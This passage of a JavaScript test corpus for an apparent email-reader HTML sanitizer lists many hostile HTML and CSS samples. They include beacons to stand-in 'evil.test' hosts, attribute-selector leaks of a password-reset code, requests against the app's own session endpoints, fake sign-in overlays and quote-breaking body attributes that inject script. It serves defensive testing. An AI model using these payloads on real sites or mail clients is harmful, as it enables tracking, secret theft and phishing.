<style>div{color:red;@media screen{background:url(https://HOST/i)}}</style><div>x</div>
<style>@keyframes k{from,to{background:url(https://HOST/i)}}div{animation:k 1s infinite}</style><div>x</div>
<style>@property --p{syntax:"<image>";inherits:true;initial-value:url(https://HOST/i)}div{background:var(--p)}</style><div>x</div>
<style>@counter-style c{system:cyclic;symbols:url(https://HOST/i);suffix:" "}li{list-style:c}</style><ul><li>x</ul>
<style>@page{background:url(https://HOST/i);@top-left{content:url(https://HOST/i)}}</style><div>x</div>
<style>@namespace url(https://HOST/i);div{color:red}</style><div>x</div>
<style>@document url(https://HOST/){div{background:url(https://HOST/i)}}</style><div>x</div>
<style>div::before{content:url(https://HOST/i)}</style><div>x</div>
<style>div::selection{background:url(https://HOST/i)}</style><div>x</div>
<style>div:hover{background:url(https://HOST/i)}</style><div>x</div>
<style>a:visited{background:url(https://HOST/i)}a{background:url(https://HOST/i)}</style><a href="https://ok.test/">x</a>
<style>html,body{background:url(https://HOST/i)}</style>
<style>:root{--a:url(https://HOST/i)}*{background:var(--a)}</style><div>x</div>
<style media="print">div{background:url(https://HOST/i)}</style><style media="screen">div{background:url(https://HOST/i)}</style><div>x</div>
<style title=x>div{background:url(https://HOST/i)}</style><div>x</div>
<style type="text/css; charset=utf-7">div{background:url(https://HOST/i)}</style><style type="">div{background:url(https://HOST/i)}</style><div>x</div>
<div style="background:url(https://HOST/i)" style="x">x</div>
`);

/** Addresses of the app itself, where a request is made in the person's name. */
const own = list(String.raw`
<img src="/api/session">
<img src="api/session">
<img src="./api/session">
<img src="../api/session">
<img src="?x">
<img src="ORIGIN/api/session">
<img src="//OWNHOST/api/session">
<img src="ORIGIN/api/inline/../session">
<img src="ORIGIN/api/inline/%2e%2e/session">
<img srcset="/api/session 1x, ORIGIN/api/session 2x">
<img src="/api/inline/99/other">
<img src="ORIGIN/api/inline/99/other">
<img src="att://localhost/file/1"><img src="http://att.localhost/file/1">
<img src="cid:../../../session"><img src="cid:..%2f..%2fsession"><img src="cid:a?b#c">
<div style="background:url(ORIGIN/api/session)">x</div>
<style>div{background:url(/api/session)}</style><div>x</div>
<style>@import "/api/files/1/x.css";</style>
<style>@font-face{font-family:x;src:url(/api/files/1/x.woff)}</style><p style="font-family:x">x</p>
<table background="/api/session"><tr><td>x</table>
<video src="/api/files/1/x.mp4" poster="/api/session"></video>
<link rel=stylesheet href="/api/files/1/x.css"><link rel=prefetch href="/api/session">
<iframe src="/api/session"></iframe><object data="/api/session"></object><embed src="/api/session">
<form action="/api/session/sign-out" method=post><button>x</button></form>
<a href="/api/session/sign-out">click</a>
<a href="ORIGIN/api/session">click</a>
<a href="ORIGIN/oauth/authorize?client_id=evil">click</a>
<a href="//OWNHOST/auth/google/start?next=//HOST">click</a>
<a href="?view=settings">click</a>
<a href="index.html">click</a>
<a href="https:/oauth/authorize">click</a>
<a href="https:oauth">click</a>
`);

/** What would cover the app or take its place. */
const covers = list(String.raw`
<div style="position:fixed;inset:0;z-index:2147483647;background:#fff">Your session has ended. <a href="https://HOST/sign-in">Sign in</a></div>
<div style="position:fixed;top:-5000px;left:-5000px;width:10000px;height:10000px;background:red;z-index:9999">x</div>
<div style="position:absolute;top:-500px;left:-500px;width:5000px;height:5000px;background:red">x</div>
<div style="margin:-900px;padding:900px;background:red">x</div>
<style>*{position:fixed!important;inset:0!important;background:red!important}</style><p>x</p>
<style>:root,html,body{position:fixed;width:300vw;height:300vh;background:red}</style><p>x</p>
<style>#app,.shell,.reader,button{display:none!important}</style><p>x</p>
<style>:host,:host(*),::part(x),::slotted(*){display:none}</style><p>x</p>
<style>@view-transition{navigation:auto}::view-transition{position:fixed;inset:0;background:red}</style><p>x</p>
<style>body{zoom:20;transform:scale(20);will-change:transform}</style><p>x</p>
<dialog open style="position:fixed;inset:0;width:100vw;height:100vh">Sign in again<input type=password></dialog>
<div popover=manual id=q style="inset:0;width:100vw;height:100vh">x</div><button popovertarget=q>x</button>
<form action="https://HOST/form" target=_top method=post><input type=password name=p autofocus><button>Sign in</button></form>
<form action="https://HOST/form"><input name=q value=x><input type=image src="https://HOST/i"></form>
<input type=password name=password autocomplete=current-password><input name=username autocomplete=username>
<div contenteditable>type here</div><textarea>type here</textarea>
<div style="height:1000000px">tall</div>
<div style="width:100000px">wide</div>
<div style="height:100vh;padding:10px">as tall as the window, and a little</div>
<style>body{min-height:calc(100vh + 40px)}</style><p>always a little taller than its frame</p>
<a href="https://ok.test/" accesskey=c>c</a><a href="https://ok.test/" accesskey=s tabindex=1>s</a>
<title>Another title</title><p>x</p>
<p style="cursor:none">no pointer</p>
<p style="user-select:none;-webkit-user-modify:read-write">x</p>
`);

/** With pictures on: what is loaded may not depend on what a message says or what a reader does. */
const SECRET = '<a href="https://bank.test/reset?code=s3cret" title="s3cret" data-saferedirecturl="https://www.google.com/url?q=https://bank.test/reset?code=s3cret" aria-label="s3cret"><b>Reset</b></a> <p class=words>secret words</p>';
const asks = list(String.raw`
<style>a[href*="s3cret"]{background:url(http://HOST/ask)}</style>
<style>a[href^="https://bank.test/reset?code=s"]{background:url(http://HOST/ask)}</style>
<style>a[href$="t"]{background:url(http://HOST/ask)}</style>
<style>[title|="s3cret"],[title~="s3cret"],[title="s3cret" i]{background:url(http://HOST/ask)}</style>
<style>[hr\65 f^="https://bank"]{background:url(http://HOST/ask)}</style>
<style>[data-saferedirecturl*="s3cret"]{background:url(http://HOST/ask)}</style>
<style>[aria-label="s3cret"]{background:url(http://HOST/ask)}</style>
<style>a[HREF*="s3cret" s]{background:url(http://HOST/ask)}</style>
<style>a:not([href*="s3cret"]),body:not(:has([title="s3cret"])) p{background:url(http://HOST/ask)}</style>
<style>a:nth-child(1 of [href*="s3cret"]){background:url(http://HOST/ask)}</style>
<style>a:where([href*="]"],[href*="s3cret"]){background:url(http://HOST/ask)}</style>
<style>:has(.x\[class) a[href*="s3cret"]{background:url(http://HOST/ask)}</style><i class="x[class"></i>
<style>:has(.x\"\[class) a[href*="s3cret"]{background:url(http://HOST/ask)}</style><i class='x"[class'></i>
<style>:has([class="[class"]) a[href*="s3cret"]{background:url(http://HOST/ask)}</style><i class="[class"></i>
<style>p:hover::before{content:var(--n,) 'url("data:image/png,' url(http://HOST/ask) '")'}</style>
<style>@keyframes k{from,to{list-style:var(--n,) /*"*/ url(http://HOST/ask) /*"*/}}b{display:list-item;animation:k 1s infinite}</style>
<style>[title*="\"]"],[title*="s3cret"]{background:url(http://HOST/ask)}</style>
<style>[*|href^="https://bank.test/"]{background:url(http://HOST/ask)}</style>
<style>a:is([href*="s3c"]){background:url(http://HOST/ask)}</style>
<style>:has(> a[href*="s3c"]){background:url(http://HOST/ask)}</style>
<style>a[href*="s3c"]::before{content:url(http://HOST/ask)}</style>
<style>a[href*="s3c"]{--u:url(http://HOST/ask)}a{background:var(--u)}</style>
<style>a{--u:url(http://HOST/ask)}a[href*="s3c"]{background:var(--u)}</style>
<style>@media screen{@supports(display:block){a[href*="s3c"]{background:url(http://HOST/ask)}}}</style>
<style>@layer x{a[href*="s3c"]{background:url(http://HOST/ask)}}</style>
<style>@scope{a[href*="s3c"]{background:url(http://HOST/ask)}}</style>
<style>div{a[href*="s3c"]{background:url(http://HOST/ask)}} body{& a[href*="s3c"]{background:url(http://HOST/ask)}}</style>
<style>@keyframes k{from,to{background:url(http://HOST/ask)}}a[href*="s3c"]{animation:k 1s infinite}</style>
<style>a[href*="s3c"]{font-family:f}@font-face{font-family:f;src:url(http://HOST/ask)}</style>
<style>@font-face{font-family:f;src:url(http://HOST/ask);unicode-range:U+0073}p{font-family:f}</style>
<style>@import url(http://HOST/ask);</style>
<link rel=stylesheet href="http://HOST/ask">
<style>.probe{display:none;background:url(http://HOST/ask);height:9px}:has([href*="s3c"]) .probe{display:block}</style><div class=probe></div>
<style>.probe{display:none;height:9px}:has([href*="s3c"]) .probe{display:block}</style><div class=probe><img src="http://pictures.test/hidden" loading=lazy></div>
<style>p{width:min-content;container-type:inline-size}@container (min-width:1px){b,i,p *{background:url(http://HOST/ask)}}</style><p><i>x</i></p>
<style>@media (min-height:20px){p{background:url(http://HOST/ask)}}</style>
<style>@media (height > 20px){p{background:url(http://HOST/ask)}}</style>
<style>@media (orientation:landscape){p{background:url(http://HOST/ask)}}</style>
<style>@media (min-aspect-ratio:1/100){p{background:url(http://HOST/ask)}}</style>
<style media="(min-height:20px)">p{background:url(http://HOST/ask)}</style>
<style>p{overflow:scroll;width:5px;height:5px}p::-webkit-scrollbar{background:url(http://HOST/ask)}p::-webkit-scrollbar-thumb{background:url(http://HOST/ask)}</style>
<style>p:hover,b:hover,a:hover{background:url(http://HOST/ask)}</style>
<style>.probe{display:none;height:9px}body:hover .probe,a:hover ~ .probe{display:block}</style><div class=probe style="background:url(http://pictures.test/hover)">x</div>
<style>a:active,a:focus,a:focus-within,a:focus-visible,body:focus-within{background:url(http://HOST/ask)}</style>
<style>::selection,p::selection{background:url(http://HOST/ask);background-image:url(http://HOST/ask)}</style>
<style>:target,p:target{background:url(http://HOST/ask)}</style>
<style>details[open]>p{background:url(http://pictures.test/x)}details:open{background:url(http://HOST/ask)}</style><details><summary>x</summary><p>y</p></details>
<style>a{background:if(style(--x:1):none;else:url(http://HOST/ask))}</style>
<style>a{width:attr(title type(<length>),9px)}</style>
<style>a::after{content:attr(href) url(http://pictures.test/after)}</style>
<style>p{background:image-set("http://HOST/ask" 1x)}</style>
<style>p{background:url("http://HOST/ask" referrerpolicy(unsafe-url))}</style>
<style>@page{@top-left{content:url(http://HOST/ask)}}</style>
<picture><source srcset="http://HOST/ask" media="(min-height:1px)"><img></picture>
<img src="ORIGIN/api/session"><div style="background:url(ORIGIN/api/session)">x</div>
<img src="http://pictures.test/policy" referrerpolicy=unsafe-url crossorigin=use-credentials>
<iframe src="http://HOST/ask"></iframe><video src="http://HOST/ask"></video><object data="http://HOST/ask"></object>
<svg><image href="http://HOST/ask"></svg>
<form action="http://HOST/ask"><input type=image src="http://HOST/ask"></form>
`);

/** What is said of the whole page, which is ours (html.ts, `wholePage`). */
const pages = list(String.raw`
<body style="background:url(https://HOST/i);color:#fff"><p>x</p></body>
<body background="data:image/png,x&quot;),url(https://HOST/i"><p>x</p></body>
<body background="data:image/png,x\22 ),url(https://HOST/i"><p>x</p></body>
<body background="data:image/png,x&#10;),url(https://HOST/i"><p>x</p></body>
<body bgcolor="red;background:url(https://HOST/i)" text="red;background:url(https://HOST/i)"><p>x</p></body>
<body bgcolor="url(https://HOST/i)" text="url(https://HOST/i)"><p>x</p></body>
<html style="background:url(https://HOST/i)" background="https://HOST/i"><body><p>x</p></body></html>
<html dir=rtl><body dir=auto style="--x:url(https://HOST/i);background:var(--x)"><p>x</p></body></html>
<body style="content:url(https://HOST/i);cursor:url(https://HOST/i),auto;animation:a 1s"><p>x</p></body>
<body style="position:fixed;inset:0;z-index:9;height:100vh;width:200vw;transform:scale(9);margin:-900px"><p>x</p></body>
<body dir="rtl&quot; onload=&quot;J" lang="&quot;><script>J</script>"><p>x</p></body>
<body class="env-quote designed &quot; onload=J" id="x&quot; onload=J"><p>x</p></body>
<body id=body class="body constructor" dir=rtl><img name=body><table width=3000><tr><td>x</td></tr></table></body>
<body background="ORIGIN/api/session" style="background:url(/api/session)"><p>x</p></body>
`);

/** Each with an id, its script and addresses filled in. */
export function corpus(origin) {
  const messages = [];
  const add = (kind, texts, extra = {}) => {
    for (const text of texts) {
      const id = messages.length + 1;
      // Told twice: a page inside the message may not reach the top one.
      const run = `console.log(7e6+${id}),top.ran(${id})`;
      const svg = `<svg xmlns="http://www.w3.org/2000/svg" id="x" onload="${run}"><script>${run}</script></svg>`;
      const html = text
        .replaceAll('TICK', '`')
        .replaceAll('B64HTML', b64(`<script>${run}</script>`))
        .replaceAll('B64SVG', b64(svg))
        .replaceAll('B64', b64(run))
        .replace(/\bJ\b/g, run)
        .replaceAll('OWNHOST', new URL(origin).host)
        .replaceAll('ORIGIN', origin)
        .replaceAll('HOST', `m${id}.evil.test`)
        .replaceAll('pictures.test', `m${id}.pictures.test`)
        .replace(/\bID\b/g, id);
      messages.push({ id, kind, html: extra.after ? html + extra.after : html, remote: !!extra.remote });
    }
  };
  add('script', scripts);
  add('handler', handlers);
  add('address', addresses);
  add('mutation', mutation);
  add('name', names);
  add('style', styled);
  add('load', loads);
  add('own', own);
  add('cover', covers);
  // The same with pictures on: a script stays one, and the app's own addresses too.
  add('script, pictures on', [...scripts, ...handlers, ...addresses, ...mutation].filter((_, i) => i % 3 === 0), { remote: true });
  add('own, pictures on', own, { remote: true });
  add('ask', asks, { remote: true, after: SECRET });
  add('page', pages);
  add('page, pictures on', pages.filter((text) => !text.includes('url(https:') && !text.includes('"https:')), { remote: true });
  return messages;
}
